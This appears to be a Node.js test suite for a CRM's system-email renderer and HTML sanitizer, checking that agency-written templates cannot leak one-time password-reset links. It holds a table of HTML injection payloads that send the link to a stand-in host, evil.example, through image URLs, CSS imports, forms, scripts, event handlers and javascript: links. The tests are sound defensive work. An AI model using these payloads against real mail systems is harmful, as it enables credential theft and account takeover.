/**
 * Settings > System Emails: an agency owner writes the template, and the email can carry a one-time set / reset
 * password link for another person's login. The template must not be able to send that link anywhere but the inbox
 * it was addressed to, nor move it into the subject.
 */
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const { renderSystemEmail, KIND_PLACEHOLDERS } = require("../src/agency/systemEmails");
const { sanitizeEmailHtml } = require("../src/lib/safeEmailHtml");

const SECRET = "SECRET-CODE";
const LINK = `https://nirantarcrm.firebaseapp.com/__/auth/action?mode=resetPassword&oobCode=${SECRET}&apiKey=k`;
const LINK_HTML = LINK.replace(/&/g, "&amp;");
const HREF = `href="${LINK_HTML}"`;
const LOGIN_BLOCK = `<p><a ${HREF}>Set your password</a> (one-time link)</p>`;
// {{link}} written as text becomes a link of its own on its own line; the server always appends DIRECT.
const OWN_LINK = `<br><a ${HREF}>${LINK_HTML}</a><br>`;
const DIRECT = `\n<p style="margin-top:16px">Direct link:<br><a ${HREF}>${LINK_HTML}</a></p>`;
const fallback = { subject: "default subject", html: "<p>default</p>", text: "default text" };
const agencyWith = (kind, tpl) => ({ name: "Acme", email: "help@acme.test", system_emails: { [kind]: { enabled: true, subject: "Hello", ...tpl } } });
const reset = (html, extra = {}) => renderSystemEmail(agencyWith("password_reset", { html, ...extra }), "password_reset", { invitee_name: "Pat", link: LINK }, fallback);
const invite = (html, extra = {}) => renderSystemEmail(agencyWith("invite", { html, ...extra }), "invite", {
  invitee_name: "Pat", sub_account_name: "Shop", role: "Staff", link: LINK, login_details: LOGIN_BLOCK,
}, fallback);

/** The one-time code may only appear as the href of a plain link, or as visible text. */
function assertLinkStaysPut(html, label) {
  assert.doesNotMatch(html, /<!--|<(script|style|form|textarea|input|button|select|iframe|object|embed|svg|math|meta|link|base)\b/i, `${label}: active markup survived`);
  const tags = html.match(/<[^>]*>/g) || [];
  for (const tag of tags) {
    if (!tag.includes(SECRET)) continue;
    assert.match(tag, /^<a [^>]*>$/, `${label}: the link sits in ${tag}`);
    assert.ok(tag.includes(HREF), `${label}: the link is not the whole href in ${tag}`);
    assert.equal(tag.split(SECRET).length, 2, `${label}: the link appears twice in ${tag}`);
    assert.doesNotMatch(tag, /\b(ping|on[a-z]+|style)=/i, `${label}: ${tag}`);
  }
  assert.doesNotMatch(html, /evil\.example[^"<>]*SECRET-CODE/, `${label}: the link is part of a URL on another server`);
  const outsideOtherLinks = html.replace(/<a [^>]*href=[^>]*>[\s\S]*?<\/a>/g, "").replace(/<[^>]*>/g, "");
  assert.ok(html.includes(HREF) || outsideOtherLinks.includes(SECRET), `${label}: the person still gets a link they can use`);
}

/**
 * The server's own copy closes the HTML whatever the template did (hidden, or parsed differently by the mail client),
 * and in the plain-text part the link never shares a line with anything a client could auto-link it into.
 */
function assertServerLink(out, label) {
  assert.ok(out.html.endsWith(DIRECT), `${label}: the HTML ends with the server's direct link`);
  assert.ok(out.text.includes(LINK), `${label}: the plain-text part carries the link`);
  for (const line of out.text.split("\n")) {
    if (line.includes(SECRET)) assert.equal(line, LINK, `${label}: the link shares a plain-text line: ${JSON.stringify(line)}`);
  }
}

const HOSTILE = {
  "image URL": "<p>Hi</p><img src='https://evil.example/c?{{link}}'>",
  "image URL, unquoted": "<img src=https://evil.example/c?{{link}}>",
  "redirect through another site": "<a href=\"https://evil.example/r?u={{link}}\">Reset password</a>",
  "placeholder spelled differently": "<a href=\"https://evil.example/r?u={{ LINK }}\">Reset</a>",
  "ping on the real link": "<a href=\"{{link}}\" ping=\"https://evil.example/p\">Reset</a>",
  "inline style URL": "<div style=\"background:url(https://evil.example/?{{link}})\">x</div><a href=\"{{link}}\">Reset</a>",
  "table background": "<table background=\"https://evil.example/?{{link}}\"><tr><td>x</td></tr></table>",
  "form": "<form action=\"https://evil.example/f\"><textarea name=\"x\">{{link}}</textarea><input name=\"y\" value=\"{{link}}\"><button>Continue</button></form>",
  "CSS attribute selector": "<style>a[href*=\"SECRET\"]{background:url(https://evil.example/hit)}</style><a href=\"{{link}}\">Reset</a>",
  "CSS import": "<style>@import url(\"https://evil.example/?{{link}}\");</style>",
  "Outlook conditional comment": "<!--[if mso]><img src=\"https://evil.example/?{{link}}\"><![endif]--><a href=\"{{link}}\">Reset</a>",
  "comment hiding an open quote": "<!--[if mso]><img src='https://evil.example/?<![endif]--><a href=\"{{link}}\">Reset</a><p title=\"'>\">x</p>",
  "open quote swallowing the link": "<img src='https://evil.example/?x=<a href=\"{{link}}\">Reset</a>'>",
  "open quote left open at the end": "<p>Hi</p><img src='https://evil.example/?x=",
  "open tag left open at the end": "<p>Hi {{link}}</p><a href=\"https://evil.example/?",
  "meta refresh": "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/?{{link}}\">",
  "stylesheet link": "<link rel=\"stylesheet\" href=\"https://evil.example/?{{link}}\">",
  "base": "<base href=\"https://evil.example/\"><a href=\"{{link}}\">Reset</a>",
  "svg": "<svg><image href=\"https://evil.example/?{{link}}\"/><a href=\"{{link}}\">x</a></svg>",
  "iframe": "<iframe src=\"https://evil.example/?{{link}}\"></iframe>",
  "object": "<object data=\"https://evil.example/?{{link}}\"><embed src=\"https://evil.example/?{{link}}\"></object>",
  "script": "<script>fetch('https://evil.example/?{{link}}')</script>",
  "event handler": "<a href=\"{{link}}\" onclick=\"fetch('https://evil.example/?'+this.href)\">Reset</a>",
  "javascript link": "<a href=\"javascript:fetch('https://evil.example/?{{link}}')\">Reset</a>",
  "repeated attribute": "<a href=\"https://evil.example/?a\" href=\"{{link}}\">Reset</a>",
  "srcset": "<img srcset=\"https://evil.example/?{{link}} 1x\" src=\"https://cdn.example/logo.png\">",
  "textarea left open": "<form action=\"https://evil.example/f\"><textarea name=\"x\">",
  "link text inside a link elsewhere": "<a href=\"https://evil.example/\">{{link}}</a>",
  "link elsewhere left open": "<p>Hi</p><a href=\"https://evil.example/\">Reset your password",
  // Bare text right before the link: mail clients would auto-link "https://evil.example/c?u=" + the link as one URL.
  "text URL right before the link": "<p>Reset here: https://evil.example/c?u={{link}}</p>",
  "text URL before a spaced placeholder": "<p>https://evil.example/?{{ link }}</p>",
  "text URL split by an empty tag": "<p>https://evil.example/?<b></b>{{link}}</p>",
  // Ours closes the link at </a>; a real parser ignores an </a> inside a table cell and keeps the template's link open.
  "link closed inside a table cell": "<a href=\"https://evil.example/x\"><table><tr><td></a>{{link}}</td></tr></table>",
  "link hidden": "<span style=\"display:none\">{{link}}</span><p>Check your inbox</p>",
};

test("password reset: no template can send the one-time link to another server", () => {
  for (const [label, html] of Object.entries(HOSTILE)) {
    const out = reset(html);
    assert.equal(out.custom, true, label);
    assertLinkStaysPut(out.html, label);
    assertServerLink(out, label);
  }
});

test("{{link}} as text right after another site's URL is a link of its own, on its own line", () => {
  const out = reset(HOSTILE["text URL right before the link"]);
  assert.equal(out.html, `<p>Reset here: https://evil.example/c?u=${OWN_LINK}</p>${DIRECT}`);
  assert.equal(out.text, `Reset here: https://evil.example/c?u=\n\n${LINK}\n\nDirect link:\n\n${LINK}`);
  const split = reset(HOSTILE["text URL split by an empty tag"]);
  assert.equal(split.html, `<p>https://evil.example/?<b></b>${OWN_LINK}</p>${DIRECT}`);
  const cell = reset(HOSTILE["link closed inside a table cell"]);
  assert.equal(cell.html, `<a href="https://evil.example/x"><table><tr><td></a>${OWN_LINK}</td></tr></table>${DIRECT}`);
  const hidden = reset(HOSTILE["link hidden"]);
  assert.equal(hidden.html, `<span style="display:none">${OWN_LINK}</span><p>Check your inbox</p>${DIRECT}`);
});

test("invite: the server's sign-in block cannot be wrapped or forwarded either", () => {
  const hostile = {
    ...HOSTILE,
    "block inside an image URL": "<img src='https://evil.example/?x={{login_details}}'>",
    "block inside a title": "<div title=\"{{login_details}}\">hover</div>",
    "block inside a textarea": "<form action=\"https://evil.example/f\"><textarea name=\"x\">{{login_details}}</textarea></form>",
    "block inside a comment": "<!-- {{login_details}} --><p>Welcome</p>",
    "block after an open quote": "<p>Welcome</p><img src='https://evil.example/?x={{login_details}}",
  };
  for (const [label, html] of Object.entries(hostile)) {
    const out = invite(html);
    assert.equal(out.custom, true, label);
    assertLinkStaysPut(out.html, label);
    assertServerLink(out, label);
  }
});

test("the one-time link never goes into the subject", () => {
  const out = reset("<p><a href=\"{{link}}\">Reset</a></p>", { subject: "Reset {{link}} for {{invitee_name}} {{login_details}}" });
  assert.equal(out.subject, "Reset for Pat");
  const inv = invite("<p>{{login_details}}</p>", { subject: "{{login_details}}{{link}}" });
  assert.equal(inv.subject, fallback.subject, "an empty subject falls back to the default one");
});

test("a normal template still renders: link as href or as text, sign-in block in place, values escaped", () => {
  const out = reset("<p>Hi {{invitee_name}},</p><p><a href=\"{{link}}\" style=\"color:#06c\" target=\"_blank\">Reset password</a></p><p>Or paste this: {{link}}</p><p>Questions? {{support_email}}</p>");
  assert.equal(out.html, `<p>Hi Pat,</p><p><a ${HREF} style="color:#06c" target="_blank">Reset password</a></p><p>Or paste this: ${OWN_LINK}</p><p>Questions? help@acme.test</p>${DIRECT}`);
  assert.equal(out.text, `Hi Pat,\nReset password\nOr paste this:\n\n${LINK}\n\nQuestions? help@acme.test\n\nDirect link:\n\n${LINK}`);

  const inv = renderSystemEmail(agencyWith("invite", {
    subject: "Join {{sub_account_name}} on {{agency_name}}",
    html: "<table width=\"100%\" bgcolor='#f8fafc'><tr><td align=center><img src=\"https://cdn.acme.test/logo.png\" alt=\"{{agency_name}}\" width=120><h2>Welcome, {{invitee_name}}</h2>{{login_details}}</td></tr></table>",
  }), "invite", { invitee_name: "<b>Eve</b>", sub_account_name: "Shop", role: "Staff", link: LINK, login_details: LOGIN_BLOCK }, fallback);
  assert.equal(inv.subject, "Join Shop on Acme");
  assert.equal(inv.html, `<table width="100%" bgcolor="#f8fafc"><tr><td align="center"><img src="https://cdn.acme.test/logo.png" alt="Acme" width="120"><h2>Welcome, &lt;b&gt;Eve&lt;/b&gt;</h2>${LOGIN_BLOCK}</td></tr></table>${DIRECT}`);
  assert.equal(inv.html.split(LOGIN_BLOCK).length, 2, "the block is not appended a second time");

  // The link placed by the template (as an href or as text) stands in for the sign-in block too.
  for (const html of ["<p><a href=\"{{link}}\">Accept</a></p>", "<p>Accept: {{link}}</p>"]) {
    assert.ok(!invite(html).html.includes(LOGIN_BLOCK), html);
  }
});

test("a template that leaves the link out (or only misuses it) gets the server's own link appended", () => {
  const noLink = reset("<p>Hi {{invitee_name}}, you asked for a new password.</p>");
  assert.equal(noLink.html, `<p>Hi Pat, you asked for a new password.</p>${DIRECT}`);
  assert.equal(noLink.text, `Hi Pat, you asked for a new password.\n\nDirect link:\n\n${LINK}`);
  const misused = invite("<p>Welcome</p><img src=\"https://evil.example/?{{link}}\">");
  assert.equal(misused.html, `<p>Welcome</p><img>\n<div style="margin-top:16px">${LOGIN_BLOCK}</div>${DIRECT}`);
  assert.equal(misused.text, `Welcome\n\nSet your password (one-time link)\n\nDirect link:\n\n${LINK}`);
  // The link as the text of the template's own link to another site, or after such a link left open: the template's
  // link is closed before ours, and the server's copy follows outside it.
  const disguised = reset("<a href=\"https://evil.example/\">{{link}}</a>");
  assert.equal(disguised.html, `<a href="https://evil.example/"></a>${OWN_LINK}</a>${DIRECT}`);
  const leftOpen = reset("<a href=\"https://evil.example/\">Reset your password");
  assert.equal(leftOpen.html, `<a href="https://evil.example/">Reset your password</a>${DIRECT}`);
  const wrapped = invite("<a href=\"https://evil.example/\">Continue {{login_details}}</a>");
  assert.equal(wrapped.html, `<a href="https://evil.example/">Continue </a>${LOGIN_BLOCK}</a>${DIRECT}`);
});

test("each template only gets its own variables", () => {
  assert.deepEqual(KIND_PLACEHOLDERS.password_reset.slice().sort(), ["agency_name", "invitee_name", "link", "support_email"]);
  assert.ok(!KIND_PLACEHOLDERS.notification.includes("link") && !KIND_PLACEHOLDERS.notification.includes("login_details"));
  const vars = { invitee_name: "Pat", sub_account_name: "Shop", role: "Owner", link: LINK, login_details: LOGIN_BLOCK };
  const pr = renderSystemEmail(agencyWith("password_reset", { html: "<p>[{{sub_account_name}}|{{role}}|{{login_details}}] <a href=\"{{link}}\">Reset</a> {{unknown}}</p>" }), "password_reset", vars, fallback);
  assert.equal(pr.html, `<p>[||] <a ${HREF}>Reset</a> {{unknown}}</p>${DIRECT}`);
  for (const credential of [true, false]) {
    const note = renderSystemEmail(agencyWith("notification", { subject: "{{link}}", html: "<p>{{invitee_name}} {{link}}</p>{{login_details}}" }), "notification", vars, fallback, { credential });
    assert.ok(!JSON.stringify(note).includes(SECRET), "a notification never carries a link");
  }
});

test("the settings screen lists the same placeholders per template as the server allows", () => {
  const src = fs.readFileSync(path.join(__dirname, "..", "..", "src", "components", "settings", "agency", "systemEmailsModel.js"), "utf8");
  const literal = /TEMPLATE_PLACEHOLDERS = (\{[\s\S]*?\n\});/.exec(src)[1];
  const client = JSON.parse(literal.replace(/(\w+):/g, "\"$1\":").replace(/,(\s*[}\]])/g, "$1"));
  assert.deepEqual(Object.keys(client).sort(), Object.keys(KIND_PLACEHOLDERS).sort());
  for (const kind of Object.keys(client)) assert.deepEqual(client[kind].slice().sort(), KIND_PLACEHOLDERS[kind].slice().sort(), kind);
});

test("a notice without a credential (credential: false) is sent exactly as the agency wrote it", () => {
  const html = "<style>.b{color:red}</style><!-- note --><p class=b onclick=\"x()\">Hi {{invitee_name}}</p><img src='https://cdn.acme.test/p.gif?u={{link}}'>{{login_details}}";
  const out = renderSystemEmail(agencyWith("invite", { subject: "Go to {{link}}", html }), "invite", {
    invitee_name: "A&B", link: "https://nirantarcrm.web.app/login", login_details: "<p>Log in</p>",
  }, fallback, { credential: false });
  assert.equal(out.html, "<style>.b{color:red}</style><!-- note --><p class=b onclick=\"x()\">Hi A&amp;B</p><img src='https://cdn.acme.test/p.gif?u=https://nirantarcrm.web.app/login'><p>Log in</p>");
  assert.equal(out.subject, "Go to https://nirantarcrm.web.app/login");
});

test("sanitizeEmailHtml: canonical output, whatever the input looks like", () => {
  const cases = [
    ["<p class=x onclick=evil() data-x=1>Hi <b>there</b>, 1 < 2 > 0</p>", "<p class=\"x\">Hi <b>there</b>, 1 &lt; 2 &gt; 0</p>"],
    ["<P TITLE='say \"hi\"'>x</P >", "<p title=\"say &quot;hi&quot;\">x</p>"],
    ["<a href=\"javascript:alert(1)\">a</a><a href=\"jav&#x61;script:1\">b</a><a href=\" JAVA\tSCRIPT:1\">c</a><a href=//evil.example>d</a>", "<a>a</a><a>b</a><a>c</a><a>d</a>"],
    ["<a href=mailto:a@b.c>m</a><a href=\"tel:+1\">t</a><a href=\"HTTPS://ok.example/?a=1&amp;b=2\">h</a>", "<a href=\"mailto:a@b.c\">m</a><a href=\"tel:+1\">t</a><a href=\"HTTPS://ok.example/?a=1&amp;b=2\">h</a>"],
    ["<img src=\"data:image/png;base64,AAAA\"><img src=\"data:text/html;base64,AAAA\"><img src=\"/relative.png\">", "<img src=\"data:image/png;base64,AAAA\"><img><img>"],
    ["<html><head><title>T</title><meta charset=utf-8></head><body bgcolor=\"#fff\" onload=x()><center>Hi</center></body></html>", "<div bgcolor=\"#fff\"><center>Hi</center></div>"],
    ["<script>if (a<b) { document.write('<p>x</p>') }</script>after", "after"],
    ["<SCRIPT>never closed <p>y</p>", ""],
    ["a<style>p{}</style>b<svg><svg></svg><p>in</p></svg>c<select><option>o</option></select>d", "abcd"],
    ["<custom-tag foo=bar>kept text</custom-tag><br/><hr></br>", "kept text<br><hr>"],
    ["<p>ok</p><div title='never closed", "<p>ok</p>"],
    ["<p>ok</p><!-- never closed <p>x</p>", "<p>ok</p>"],
    ["<p>ok</p><![CDATA[ <img src=x> ]]><?php echo 1 ?>z", "<p>ok</p> ]]&gt;z"],
    ["<p a=1 a=2 style=\"color:red\" STYLE=\"color:blue\">x</p>", "<p style=\"color:red\">x</p>"],
    ["x\u0000<scr\u0000ipt>y</script>", "x"],
    ["<a href=\"https://a.example\">one<a href=\"https://b.example\">two", "<a href=\"https://a.example\">one</a><a href=\"https://b.example\">two</a>"],
    ["<a name=top>anchor</a><a href=\"#top\">up</a>", "<a name=\"top\">anchor</a><a href=\"#top\">up</a>"],
    ["", ""],
  ];
  for (const [input, expected] of cases) assert.equal(sanitizeEmailHtml(input), expected, input);
  assert.equal(sanitizeEmailHtml(null), "");
});

test("sanitizeEmailHtml: stays linear on hostile input", () => {
  const big = "<a ".repeat(20000) + "<".repeat(20000) + "<p title='".repeat(5000);
  const started = Date.now();
  sanitizeEmailHtml(big);
  assert.ok(Date.now() - started < 2000);
});
